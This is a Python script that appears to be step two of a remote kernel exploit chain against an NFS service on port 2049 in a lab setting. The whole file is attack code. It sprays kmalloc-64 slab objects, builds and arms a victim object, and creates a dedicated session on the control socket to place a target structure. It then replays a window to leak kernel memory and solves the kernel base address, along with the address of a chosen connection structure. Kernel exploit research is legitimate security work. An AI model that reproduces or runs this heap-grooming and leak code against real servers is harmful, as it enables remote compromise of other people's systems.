#!/usr/bin/env python3
"""E2E step 2 (remote-only): after the victim page and its kmalloc-64 page+1
exist, CREATE a dedicated 42-slot session ON THE CONTROL SOCKET.  Its conn
allocation lands in the active kmalloc-64 page (= page+1) and is identifiable
in the blob as the only conn whose cn_session is unique.

The control socket (ch.cn) is therefore the trigger socket; no socket<->conn
mapping probe is needed.
"""
import os
import struct
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
FIX = int(os.environ.get("S2_FIX", "2600"))
os.environ.setdefault("TF_QUIET", "1")
os.environ.setdefault("TF_KC", "0")
os.environ["SAC"] = os.environ.get("S2_SAC", "1")
os.environ["GUARD"] = os.environ.get("S2_GUARD", "1")
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, "/home/lab/nfs2root/experiments")
import tf2_endgame2 as T   # noqa: E402
import zf_exploit3 as Z    # noqa: E402
import e1_tmpbuf as E      # noqa: E402
from blocked_e2e_s1 import solve_base, conns_in   # noqa: E402


def main():
    ch = T._new_chain()
    ch.fill96(why="s2")
    _s, made = E.spray_names(ch, FIX, tag=0x53320000, sock=ch.cn)
    print("[s2] fix64 %d free64=%s" % (made, E.slab_free("kmalloc-64")),
          flush=True)
    sid = T.build_victim(ch, None, index=96)
    off, _b, info = T.wire_map(ch, sid)
    if not off:
        print("[s2] no wire map", flush=True)
        return 1
    ch.map_offsets(sid, off)
    idx = {o: i for i, o in off.items()}
    w, t = idx.get(0xF00), idx.get(0xF60)
    ch.arm_candidate(sid, w)
    # dedicated session on the control socket, AFTER the victim page
    sid_d, cached, reqs = ch.cn.create_session(Z.MAXRESP_CACHED, 42, "ded")
    print("[s2] ded sid=%s cached=%d reqs=%d" %
          (sid_d.hex()[:12], cached, reqs), flush=True)
    blob, _f = T.replay_window(ch, sid, t, label="s2win")
    page1 = blob[0x1000 - (0xF60 + 0x47):]
    base, votes = solve_base(page1)
    cs = conns_in(page1)
    from collections import Counter
    cnt = Counter(c["ses"] for c in cs)
    print("[s2] page1 conns=%d base=%s votes=%d groups=%s" %
          (len(cs), None if base is None else hex(base), votes,
           [(hex(s), n) for s, n in cnt.most_common(3)]), flush=True)
    if base is not None:
        for c in cs:
            if cnt[c["ses"]] == 1:
                print("[s2] SINGLE A=%#x off=%#x ses=%#x xp=%#x nx=%#x pr=%#x "
                      "pers=%#x" %
                      (base + c["o"], c["o"], c["ses"], c["xp"], c["nx"],
                       c["pr"], c["pers"]), flush=True)
    T.rec("s2", conns=len(cs), base=None if base is None else hex(base),
          votes=votes, groups=[(hex(s), n) for s, n in cnt.most_common(3)])
    try:
        T.store_sweep(ch, sid, w, Z.build_disarm(), "disarm", 1)
    except Exception:                                    # noqa: BLE001
        pass
    T._drop_chain(ch)
    return 0


if __name__ == "__main__":
    sys.exit(main())
